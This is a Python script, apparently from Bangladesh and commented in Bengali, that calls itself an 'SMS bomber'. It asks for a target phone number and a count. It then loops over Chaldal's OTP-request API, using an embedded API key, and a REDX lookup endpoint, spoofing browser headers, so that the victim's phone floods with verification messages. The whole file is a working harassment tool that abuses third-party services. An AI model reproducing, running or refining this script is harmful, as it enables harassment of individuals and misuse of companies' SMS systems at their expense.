import requests
import time
import os

def clear():
    os.system('clear')

def main():
    clear()
    print("========================================")
    print("      BD ULTIMATE SMS BOMBER v4.0       ")
    print("========================================")
    
    # ইউজার ইনপুট
    target = input("Enter Target Number (01XXXXXXXXX): ")
    try:
        limit = int(input("How many SMS to send?: "))
    except ValueError:
        limit = 2

    # নাম্বার ফরম্যাট ঠিক করা
    redx_target = "88" + target if not target.startswith("88") else target
    clean_target = target if not target.startswith("88") else target[2:]

    # আপনার ইনস্পেক্ট করা নতুন চালডাল এপিআই সহ লিস্ট
    api_list = [
        {
            "name": "Chaldal New",
            "method": "POST",
            "url": "https://chaldal.com/yolk/api-v4/Auth/RequestOtpVerificationWithApiKey?apiKey=0cAFcWeA7DXgfDnqfebh6bRwtZbO6ow2BEUGlFowlgw13RashprLXUz0y7BDEdkpebwpy3lr8TGkMZ_UnyERC74Pi0yu7",
            "data": {"phoneNumber": target, "otpType": 1} # স্ক্রিনশটের ডাটা অনুযায়ী
        },
        {
            "name": "REDX",
            "method": "GET",
            "url": f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}"
        }
    ]

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
        "Content-Type": "application/json",
        "Referer": "https://chaldal.com/"
    }

    print(f"\nBombing started on: {target} | Limit: {limit}\n")

    sent = 0
    while sent < limit:
        for api in api_list:
            if sent >= limit: break
            
            try:
                if api.get("method") == "POST":
                    response = requests.post(api["url"], json=api["data"], headers=headers, timeout=15)
                else:
                    response = requests.get(api["url"], headers=headers, timeout=15)

                if response.status_code == 200:
                    sent += 1
                    print(f"[{sent}] SMS Sent via {api['name']} - Success!")
                else:
                    print(f"Failed via {api['name']} - Status: {response.status_code}")
            
            except Exception as e:
                print(f"Connection Error at {api['name']}")

            time.sleep(3) # ৩ সেকেন্ড বিরতি

    print("\n--- Done ---")

if __name__ == "__main__":
    main()
